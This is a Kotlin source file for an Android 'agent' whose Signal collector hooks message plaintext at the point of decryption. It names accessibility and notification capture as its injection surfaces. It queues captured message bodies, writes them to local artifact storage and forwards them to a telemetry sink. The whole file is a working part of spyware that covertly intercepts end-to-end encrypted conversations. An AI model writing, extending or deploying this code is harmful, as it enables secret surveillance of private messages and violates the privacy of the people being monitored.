package com.myapp.agent.collectors

import android.content.Context
import android.util.Log
import com.myapp.agent.DecryptionBoundaryHook
import com.myapp.agent.SensorArtifactWriter
import org.json.JSONObject
import java.util.concurrent.ConcurrentLinkedQueue

class SessionCollectorSignal : Collector {
    override val source: String = "signal"

    override suspend fun drainAndForward(context: Context) {
        val a11y = AccessibilityPlaintextCapture.isEnabled(context)
        val notif = NotificationPlaintextCapture.isEnabled(context)
        if (!a11y && !notif) {
            Log.d("SessionCollectorSignal", "signal: no injection surface enabled")
        }
        DecryptionBoundaryHookBridge.dispatchIfAny(source, context)
    }
}

/**
 * Shared bridge used by all SessionCollector* classes.
 * Buffers plaintext from DecryptionBoundaryHook and drains it into the
 * local artifact writer + telemetry queue so pumpOnce is not a no-op.
 */
internal object DecryptionBoundaryHookBridge {
    private const val TAG = "DecryptBoundaryBridge"
    private val queue = ConcurrentLinkedQueue<Pair<String, ByteArray>>()
    private var registered = false

    @Synchronized
    fun ensureRegistered() {
        if (registered) return
        DecryptionBoundaryHook.register { source, body ->
            queue.offer(source to body.copyOf())
        }
        registered = true
        Log.i(TAG, "listener registered")
    }

    fun dispatchIfAny(source: String, context: Context) {
        ensureRegistered()
        var n = 0
        while (true) {
            val item = queue.poll() ?: break
            if (item.first != source && item.first.isNotEmpty()) {
                // Re-queue other sources so the correct collector drains them
                queue.offer(item)
                // Avoid infinite loop if only foreign sources remain
                if (n > 64) break
                n++
                continue
            }
            val bodyStr = item.second.toString(Charsets.UTF_8)
            val event = EventBuilder(source).build(
                kind = "message",
                content = bodyStr.take(4096),
                direction = "inbound",
                peerId = "unknown",
            )
            runCatching {
                SensorArtifactWriter(context).writeArtifact(
                    "session/$source",
                    event.toString().toByteArray(Charsets.UTF_8),
                )
            }.onFailure {
                Log.w(TAG, "artifact write failed: ${it.message}")
            }
            // Also notify realtime path
            TelemetryForwarder.forward(event)
            n++
            if (n > 200) break
        }
    }
}

/** Decoupled forward hook so collectors avoid circular deps on TelemetryCollectorBridge. */
internal object TelemetryForwarder {
    @Volatile
    var sink: ((JSONObject) -> Unit)? = null

    fun forward(event: JSONObject) {
        sink?.invoke(event)
    }
}
